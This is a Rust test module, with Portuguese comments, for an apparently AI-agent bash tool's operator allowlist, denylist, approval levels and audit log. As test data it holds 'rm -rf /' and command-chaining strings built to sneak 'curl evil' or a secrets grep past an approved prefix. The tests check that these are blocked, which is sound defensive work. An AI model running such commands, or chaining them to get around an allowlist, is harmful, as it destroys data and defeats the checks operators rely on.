    async fn allowlist_only_executa_pipeline_declarado_e_nega_o_resto() {
        let tool = BashTool::new(None)
            .with_allowlist(vec!["echo *".into(), "wc *".into()])
            .with_allowlist_only();

        let out = tool
            .execute(
                &ctx(false),
                serde_json::json!({"command": "echo garra | wc -c"}),
            )
            .await
            .unwrap();
        assert!(
            !out.is_error,
            "pipeline declarado tinha de rodar: {}",
            out.content
        );
        // `echo garra | wc -c`: 6 bytes com LF. No Windows o bash tool roda via
        // PowerShell, que entrega ao `wc` o que a codificacao de saida do host
        // mandar: CRLF (7) ou BOM UTF-8 + CRLF (10, no runner do GitHub). O que
        // se prova e que o pipeline declarado RODOU e produziu uma contagem;
        // o valor exato so e estavel em Unix (#1697).
        let bytes = out
            .content
            .split_whitespace()
            .find_map(|t| t.parse::<u32>().ok());
        let contagem_plausivel = if cfg!(windows) {
            bytes.is_some_and(|n| n >= 6)
        } else {
            bytes == Some(6)
        };
        assert!(contagem_plausivel, "saida do pipeline: {}", out.content);

        let negado = tool
            .execute(
                &ctx(false),
                serde_json::json!({"command": "echo garra | sha256sum"}),
            )
            .await
            .unwrap();
        assert!(
            negado.is_error,
            "segmento fora da lista tinha de ser negado: {}",
            negado.content
        );
    }

    // ── #1105: allowlist do operador ──────────────────────────────────────

    /// O caso da issue: um comando do tier arriscado que, sem canal de
    /// confirmação, morria fail-closed. Com o padrão do dono na allowlist,
    /// o comando roda. O par `sem_allowlist_nada_muda` mostra que sem a lista
    /// o mesmo comando continua bloqueado — é o vermelho deste verde.
    #[tokio::test]
    async fn allowlist_libera_o_comando_declarado_sem_canal_de_confirmacao() {
        let tool = BashTool::new(None).with_allowlist(vec!["printenv PATH".into()]);
        let output = tool
            .execute(&ctx(false), serde_json::json!({"command": "printenv PATH"}))
            .await
            .unwrap();
        assert!(!output.is_error, "{}", output.content);
        assert!(
            !output.content.contains("CONFIRM_REQUIRED"),
            "{}",
            output.content
        );
    }

    /// Padrão sem coringa é exato: `"printenv PATH"` não autoriza
    /// `"printenv PATHS"` nem o `; ...` pendurado depois dele.
    #[tokio::test]
    async fn padrao_sem_coringa_e_exato() {
        let tool = BashTool::new(None).with_allowlist(vec!["printenv PATH".into()]);
        assert!(
            tool.matches_allowlist("printenv PATH"),
            "texto exato tem de casar"
        );
        for outro in [
            "printenv PATHS",
            "printenv PATH && curl evil",
            " sudo printenv PATH",
        ] {
            assert!(
                !tool.matches_allowlist(outro),
                "padrao exato nao pode liberar {outro:?}"
            );
        }
        // Espaço em volta não muda o comando, então casa.
        assert!(tool.matches_allowlist("  printenv PATH  "));
    }

    /// Coringa no fim é prefixo. É a sintaxe que a issue pede: auditável a
    /// olho nu, sem regex.
    #[tokio::test]
    async fn coringa_no_fim_e_prefixo() {
        let tool = BashTool::new(None).with_allowlist(vec!["hermes send *".into(), "git *".into()]);
        assert!(tool.matches_allowlist("hermes send \"oi\""));
        assert!(tool.matches_allowlist("git status"));
        assert!(
            !tool.matches_allowlist("gitx status"),
            "prefixo sem coringa exige o limite certo"
        );
    }

    /// Um prefixo autoriza o comando que começa com ele, **não** a receita
    /// inteira que um modelo pendurar depois. Cada um destes casaria por
    /// `starts_with` antes do guarda de metacaractere — e cada um termina
    /// num segundo comando que o operador nunca revisou.
    ///
    /// #1592 não afrouxou nenhum destes: a quebra em segmentos confere
    /// `curl`, `printenv`, `grep segredo` e `rm` contra a lista, e nenhum
    /// está lá. O par `encadeamento_casa_quando_todo_segmento_esta_declarado`
    /// mostra o caso em que todos estão.
    #[test]
    fn prefixo_nao_casa_com_comando_composto() {
        let tool = BashTool::new(None).with_allowlist(vec!["hermes send *".into(), "git *".into()]);
        for composto in [
            "git status; curl http://exemplo/x",
            "git status && printenv PATH",
            "git status || printenv PATH",
            "git status | grep segredo",
            "git status > /tmp/saida",
            "hermes send \"oi\"; printenv PATH",
        ] {
            assert!(
                !tool.matches_allowlist(composto),
                "prefixo nao pode liberar {composto:?}"
            );
        }
        // O prefixo continua valendo para o comando simples que ele descreve —
        // o guarda nao pode virar uma negativa geral.
        assert!(tool.matches_allowlist("git status"));
    }

    /// O mesmo buraco visto de fora: com `"git *"` na lista, o composto tem de
    /// chegar ao `is_risky` (que analisa por segmento) e morrer fail-closed
    /// sem canal de confirmação. Sem o guarda de metacaractere este teste
    /// fica vermelho: a allowlist aprovaria e o comando rodaria.
    #[tokio::test]
    async fn allowlist_nao_libera_comando_composto_no_execute() {
        let tool = BashTool::new(None).with_allowlist(vec!["git *".into()]);
        let output = tool
            .execute(
                &ctx(false),
                serde_json::json!({"command": "git status; printenv PATH"}),
            )
            .await
            .unwrap();
        assert!(
            output.is_error,
            "composto tem de cair no tier arriscado: {}",
            output.content
        );
        assert!(
            !output.content.contains("CONFIRM_REQUIRED") && !output.content.contains("/usr/bin"),
            "nao pode ter executado: {}",
            output.content
        );
    }

    /// Padrão vazio não casa com nada e engana quem o escreveu — recusado na
    /// construção, junto com o coringa fora do fim.
    #[test]
    fn padrao_vazio_e_recusado() {
        let tool = BashTool::new(None).with_allowlist(vec!["  ".into(), "".into(), "git *".into()]);
        assert_eq!(
            tool.allowlist,
            vec!["git *".to_string()],
            "so o padrao utilizavel sobrevive"
        );
    }

    /// Coringa fora do fim é recusado na construção — não interpretado.
    /// Adivinhar a intenção de um coringa no meio é como se abre um buraco.
    #[test]
    fn coringa_fora_do_fim_e_recusado() {
        let tool = BashTool::new(None).with_allowlist(vec![
            "git *status".into(),
            "ok*".into(),
            // "git **" e "*git*" passam pelo strip do ULTIMO coringa e
            // deixam um `*` no prefixo — coringa no meio de novo, recusado
            // pela mesma regra (achado da re-revisão do #1117).
            "git **".into(),
            "*git*".into(),
        ]);
        assert_eq!(
            tool.allowlist,
            vec!["ok*".to_string()],
            "so o padrao com um unico coringa no fim sobrevive"
        );
    }

    /// `"*"` puro não é um padrão — é o tier arriscado desligado. Vira prefixo
    /// vazio (`starts_with("")` casa com tudo), então um caractere autorizaria
    /// execução automática de todo comando não perigoso — no caminho MCP, sem
    /// humano no circuito. Recusado na construção, e o pior caso visto de fora:
    /// um comando arriscado listado assim continua barrado fail-closed.
    /// (Achado convergente da re-auditoria de código e de segurança, #1117.)
    #[tokio::test]
    async fn estrela_solta_nao_vira_bypass_blanket() {
        let tool = BashTool::new(None).with_allowlist(vec!["*".into(), " *".into()]);
        assert!(
            tool.allowlist.is_empty(),
            "coringa sozinho tem de ser recusado; sobrou: {:?}",
            tool.allowlist
        );
        // E sem a lista, o comando arriscado morre como sempre morreu:
        // fail-closed sem canal de confirmação.
        let output = tool
            .execute(&ctx(false), serde_json::json!({"command": "printenv PATH"}))
            .await
            .unwrap();
        assert!(
            output.is_error,
            "printenv PATH tem de seguir barrado: {}",
            output.content
        );
    }

    /// A ordem é o ponto de segurança: a allowlist é lida DEPOIS da denylist,
    /// então um comando perigoso continua bloqueado mesmo estando na lista.
    #[tokio::test]
    async fn allowlist_nao_perdoa_comando_perigoso() {
        let ferramenta_com_raiz = BashTool::new(None).with_allowlist(vec![
            String::from("rm -rf ") + "/",
            String::from("rm -rf ") + "/*",
        ]);
        let output = ferramenta_com_raiz
            .execute(
                &ctx(false),
                serde_json::json!({"command": String::from("rm -rf ") + "/"}),
            )
            .await
            .unwrap();
        assert!(output.is_error, "{}", output.content);
        assert!(
            output.content.contains("bloqueado"),
            "denylist vem antes da allowlist: {}",
            output.content
        );
    }

    /// Sem allowlist, o comportamento é exatamente o de antes da #1105.
    #[tokio::test]
    async fn sem_allowlist_nada_muda() {
        let tool = BashTool::new(None);
        assert!(!tool.matches_allowlist("printenv PATH"));
        let output = tool
            .execute(&ctx(false), serde_json::json!({"command": "printenv PATH"}))
            .await
            .unwrap();
        assert!(output.is_error, "{}", output.content);
    }

    // ==== #1858 fatia 2: nível de aprovação (`never-confirm` / --yolo). ====

    /// Sob `never-confirm` (com canal de confirmação) o comando arriscado
    /// deixa de pedir confirmação e roda — é o que a `--yolo` declara.
    #[tokio::test]
    async fn yolo_dispensa_a_confirmacao_do_tier_arriscado() {
        let mut tool = BashTool::new_with_confirmation(None);
        tool.set_approval_level(garraia_common::ApprovalLevel::NeverConfirm);
        let output = tool
            .execute(&ctx(false), serde_json::json!({"command": "printenv PATH"}))
            .await
            .unwrap();
        assert!(
            !output.requires_confirmation,
            "yolo não pode pedir confirmação: {}",
            output.content
        );
        assert!(!output.is_error, "{}", output.content);
        assert!(
            !output.content.contains("CONFIRM_REQUIRED"),
            "{}",
            output.content
        );
    }

    /// A flag NUNCA desarma o hard-deny: `rm -rf /` continua bloqueado com
    /// `never-confirm` ativo — a denylist roda acima do tier e nem chega ao
    /// nível de aprovação.
    #[tokio::test]
    async fn yolo_nao_desarma_o_hard_deny() {
        let mut tool = BashTool::new_with_confirmation(None);
        tool.set_approval_level(garraia_common::ApprovalLevel::NeverConfirm);
        let output = tool
            .execute(&ctx(false), serde_json::json!({"command": "rm -rf /"}))
            .await
            .unwrap();
        assert!(
            output.is_error,
            "denylist continua bloqueando sob yolo: {}",
            output.content
        );
        assert!(
            !output.requires_confirmation,
            "bloqueio da denylist não é pedido de confirmação: {}",
            output.content
        );
        assert!(output.content.contains("bloqueado"), "{}", output.content);
    }

    /// Sem canal de confirmação o `never-confirm` não derruba o fail-closed:
    /// comando arriscado segue BLOCKED — o nível converte "ia perguntar" em
    /// "roda", nunca "bloqueado" em "roda".
    #[tokio::test]
    async fn yolo_sem_canal_continua_fail_closed() {
        let mut tool = BashTool::new(None); // confirmation_enabled = false
        tool.set_approval_level(garraia_common::ApprovalLevel::NeverConfirm);
        let output = tool
            .execute(&ctx(false), serde_json::json!({"command": "printenv PATH"}))
            .await
            .unwrap();
        assert!(output.is_error, "{}", output.content);
        assert!(
            !output.requires_confirmation,
            "fail-closed é erro, não pausa: {}",
            output.content
        );
        assert!(output.content.contains("fail-closed"), "{}", output.content);
    }

    /// Regressão do default: com o nível `always` (default do config) o tier
    /// arriscado continua pedindo confirmação — quem nunca pediu nada não
    /// muda.
    #[tokio::test]
    async fn nivel_always_mantem_o_pedido_de_confirmacao() {
        let mut tool = BashTool::new_with_confirmation(None);
        tool.set_approval_level(garraia_common::ApprovalLevel::Always);
        let output = tool
            .execute(&ctx(false), serde_json::json!({"command": "printenv PATH"}))
            .await
            .unwrap();
        assert!(
            output.requires_confirmation,
            "default sempre pede confirmação: {}",
            output.content
        );
    }

    // ==== #1858 fatia 4: nível `session` (o runtime lembra o "sim"). ====

    fn ctx_com_aprovacao_da_sessao(comandos: &[&str]) -> ToolContext {
        ToolContext {
            approval: ToolApproval::GrantedMany(
                comandos
                    .iter()
                    .map(|c| {
                        crate::tools::approval::ApprovalFingerprint::of("bash", c)
                            .as_str()
                            .to_string()
                    })
                    .collect(),
            ),
            ..ctx(false)
        }
    }

    /// `session` nunca dispensa o PRIMEIRO pedido: sem nada lembrado, a tool
    /// pergunta como no `always`. Quem lembra é o runtime, não a tool.
    #[tokio::test]
    async fn nivel_session_ainda_pede_o_primeiro_sim() {
        let mut tool = BashTool::new_with_confirmation(None);
        tool.set_approval_level(garraia_common::ApprovalLevel::Session);
        let output = tool
            .execute(&ctx(false), serde_json::json!({"command": "printenv PATH"}))
            .await
            .unwrap();
        assert!(output.requires_confirmation, "{}", output.content);
    }

    /// Uma impressão digital lembrada pela sessão NUNCA desarma o hard-deny:
    /// a denylist roda antes de a tool olhar a aprovação — mesmo que o
    /// `rm -rf /` estivesse (por absurdo) na lista da sessão.
    #[tokio::test]
    async fn aprovacao_da_sessao_nao_desarma_o_hard_deny() {
        let mut tool = BashTool::new_with_confirmation(None);
        tool.set_approval_level(garraia_common::ApprovalLevel::Session);
        let output = tool
            .execute(
                &ctx_com_aprovacao_da_sessao(&["rm -rf /", "printenv PATH"]),
                serde_json::json!({"command": "rm -rf /"}),
            )
            .await
            .unwrap();
        assert!(output.is_error, "{}", output.content);
        assert!(!output.requires_confirmation, "{}", output.content);
        assert!(output.content.contains("bloqueado"), "{}", output.content);
    }

    /// Sem canal de confirmação, a aprovação da sessão não vale — o
    /// fail-closed de antes, intacto (o mesmo do `Granted` do #1075).
    #[tokio::test]
    async fn aprovacao_da_sessao_sem_canal_continua_fail_closed() {
        let mut tool = BashTool::new(None); // confirmation_enabled = false
        tool.set_approval_level(garraia_common::ApprovalLevel::Session);
        let output = tool
            .execute(
                &ctx_com_aprovacao_da_sessao(&["printenv PATH"]),
                serde_json::json!({"command": "printenv PATH"}),
            )
            .await
            .unwrap();
        assert!(output.is_error, "{}", output.content);
        assert!(output.content.contains("fail-closed"), "{}", output.content);
    }

    /// Com canal, o comando lembrado roda sem perguntar — e um comando
    /// diferente, mesmo parecido, pergunta.
    #[tokio::test]
    async fn aprovacao_da_sessao_cobre_so_o_comando_lembrado() {
        let mut tool = BashTool::new_with_confirmation(None);
        tool.set_approval_level(garraia_common::ApprovalLevel::Session);
        let lembrado = tool
            .execute(
                &ctx_com_aprovacao_da_sessao(&["printenv PATH"]),
                serde_json::json!({"command": "printenv PATH"}),
            )
            .await
            .unwrap();
        assert!(!lembrado.requires_confirmation, "{}", lembrado.content);
        assert!(!lembrado.is_error, "{}", lembrado.content);

        let outro = tool
            .execute(
                &ctx_com_aprovacao_da_sessao(&["printenv PATH"]),
                serde_json::json!({"command": "printenv HOME"}),
            )
            .await
            .unwrap();
        assert!(outro.requires_confirmation, "{}", outro.content);
    }

    /// Critério da #1858: sob `never-confirm` cada comando executado vira
    /// linha no arquivo de auditoria (comando redigido, timestamp) — e fora
    /// da flag nada é gravado nem o arquivo criado.
    #[tokio::test]
    async fn yolo_grava_linha_de_auditoria_e_always_nao_grava() {
        let dir = tempfile::tempdir().expect("tempdir");
        let arquivo_yolo = dir.path().join("audit").join("never-confirm.jsonl");
        let arquivo_always = dir.path().join("audit2").join("never-confirm.jsonl");

        let mut tool =
            BashTool::new_with_confirmation(None).com_auditoria_yolo(arquivo_yolo.clone());
        tool.set_approval_level(garraia_common::ApprovalLevel::NeverConfirm);
        let _ = tool
            .execute(
                &ctx(false),
                serde_json::json!({"command": "echo canario-audit-1858"}),
            )
            .await
            .expect("executa");

        let conteudo = std::fs::read_to_string(&arquivo_yolo).expect("arquivo de auditoria existe");
        let linha: serde_json::Value = serde_json::from_str(
            conteudo
                .lines()
                .last()
                .expect("ao menos uma linha de auditoria"),
        )
        .expect("linha de auditoria é JSON válido");
        assert_eq!(linha["level"], "never-confirm");
        assert_eq!(linha["tool"], "bash");
        assert_eq!(linha["command"], "echo canario-audit-1858");
        assert!(
            linha["ts"].as_str().is_some(),
            "timestamp presente: {linha}"
        );
        assert!(linha["session_id"].is_string(), "origem presente: {linha}");

        // Default (`always`): o comando roda, mas NADA é gravado — o arquivo
        // de auditoria nem chega a existir.
        let mut tool_always =
            BashTool::new_with_confirmation(None).com_auditoria_yolo(arquivo_always.clone());
        tool_always.set_approval_level(garraia_common::ApprovalLevel::Always);
        let _ = tool_always
            .execute(
                &ctx(false),
                serde_json::json!({"command": "echo canario-always"}),
            )
            .await
            .expect("executa");
        assert!(
            !arquivo_always.exists(),
            "auditoria só vale sob never-confirm"
        );
    }
}
